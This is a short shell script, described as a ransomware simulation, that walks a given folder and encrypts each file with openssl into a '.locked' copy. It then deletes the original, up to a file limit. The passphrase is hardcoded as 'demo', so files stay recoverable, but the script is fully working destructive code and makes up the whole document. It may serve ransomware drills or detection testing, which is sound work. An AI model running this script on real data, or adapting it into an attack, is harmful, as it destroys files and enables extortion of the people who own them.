#!/bin/sh
# Simulate a ransomware on a folder: encrypt each file with openssl into
# FILE.locked and delete the original (what Stockholm and WannaCry do).
#   ransomware.sh FOLDER [MAX_FILES]
set -eu
n=0
find "$1" -type f ! -name '*.locked' | while read -r f; do
    [ "$n" -ge "${2:-1000}" ] && break
    openssl enc -aes-256-cbc -pbkdf2 -pass pass:demo -in "$f" -out "$f.locked"
    rm -f "$f"
    n=$((n + 1))
done
